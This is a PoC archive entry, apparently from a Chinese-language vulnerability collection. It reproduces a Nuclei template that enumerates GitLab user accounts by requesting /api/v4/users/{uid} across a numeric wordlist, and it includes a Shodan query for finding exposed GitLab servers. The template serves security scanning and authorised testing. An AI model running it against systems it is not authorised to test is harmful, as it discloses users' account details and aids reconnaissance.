---
title: 'gitlab-api-user-enum: GitLab - User Information Disclosure Via Open API'
cve: ''
severity: 中危
type: ''
vendor: gitlab
product: GitLab
published: '2025-09-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/gitlab/gitlab-api-user-enum.yaml
biupoc_url: https://poc.biu.life/ti/9IBe7aqHwNg7-fVEfTHpjc89VdGvpjEGnNYV0pnr1_Rqsf7wT7CG-9yrLO1XHNJnid2DobMSH7E2dzfdxmp7UMpWKN697ohf-_-BKt8LbAWOK3AXwSQG9xw4Gou0GA
references:
- https://www.rapid7.com/blog/post/2022/03/03/cve-2021-4191-gitlab-graphql-api-user-enumeration-fixed/
- https://s4e.io/tools/gitlab-user-information-disclosure-via-openapi-scanner
- https://www.acunetix.com/vulnerabilities/web/gitlab-user-disclosure/
- https://gitlab.com/gitlab-org/gitlab/-/issues/354209
- https://nvd.nist.gov/vuln/detail/CVE-2021-4191
- https://github.com/no-one-sec/gitlab-hacker
- https://labs.withsecure.com/publications/gitlab-user-enumeration
- https://csirt.divd.nl/cases/DIVD-2022-00015/
- https://gitlab.com/gitlab-org/gitlab/-/issues/297473
- https://www.rapid7.com/db/modules/auxiliary/scanner/http/gitlab_graphql_user_enum/
---

# gitlab-api-user-enum: GitLab - User Information Disclosure Via Open API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9IBe7aqHwNg7-fVEfTHpjc89VdGvpjEGnNYV0pnr1_Rqsf7wT7CG-9yrLO1XHNJnid2DobMSH7E2dzfdxmp7UMpWKN697ohf-_-BKt8LbAWOK3AXwSQG9xw4Gou0GA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：GitLab
- **收录日期**：2025-09-01
- **PoC 状态**：Public

## 描述

GitLab - User Information is exposed Via Open API.

## PoC

```yaml
id: gitlab-api-user-enum

info:
  name: GitLab - User Information Disclosure Via Open API
  author: Suman_Kar
  severity: medium
  description: GitLab - User Information is exposed Via Open API.
  reference:
    - https://gitlab.com/gitlab-org/gitlab-foss/-/issues/40158
  metadata:
    max-request: 100
    shodan-query: http.title:"GitLab"
  tags: gitlab,enum,misconfig,disclosure,vuln

http:
  - raw:
      - |
        GET /api/v4/users/{{uid}} HTTP/1.1
        Host: {{Hostname}}
        Accept: application/json, text/plain, */*
        Referer: {{BaseURL}}

    payloads:
      uid: helpers/wordlists/numbers.txt
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        condition: and
        regex:
          - "username.*"
          - "id.*"
          - "name.*"

      - type: word
        part: header
        words:
          - "application/json"

      - type: status
        status:
          - 200
# digest: 490a0046304402204e71a95aadee7823d97dd8f6965d33e3565363ac9c4a8819fbb57f76f970ba5f02205d15db6700f72e7278e55750fca23fe7000286a8c2895e8785c6e1d53f889bce:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_gitlab-api-user-enum-gitlab-user-information-disclosure-via-open-api.yaml`](../../pocs/2025/2025_gitlab-api-user-enum-gitlab-user-information-disclosure-via-open-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/gitlab/gitlab-api-user-enum.yaml
- https://www.rapid7.com/blog/post/2022/03/03/cve-2021-4191-gitlab-graphql-api-user-enumeration-fixed/
- https://s4e.io/tools/gitlab-user-information-disclosure-via-openapi-scanner
- https://www.acunetix.com/vulnerabilities/web/gitlab-user-disclosure/
- https://gitlab.com/gitlab-org/gitlab/-/issues/354209
- https://nvd.nist.gov/vuln/detail/CVE-2021-4191
- https://github.com/no-one-sec/gitlab-hacker
- https://labs.withsecure.com/publications/gitlab-user-enumeration
- https://csirt.divd.nl/cases/DIVD-2022-00015/
- https://gitlab.com/gitlab-org/gitlab/-/issues/297473
- https://www.rapid7.com/db/modules/auxiliary/scanner/http/gitlab_graphql_user_enum/
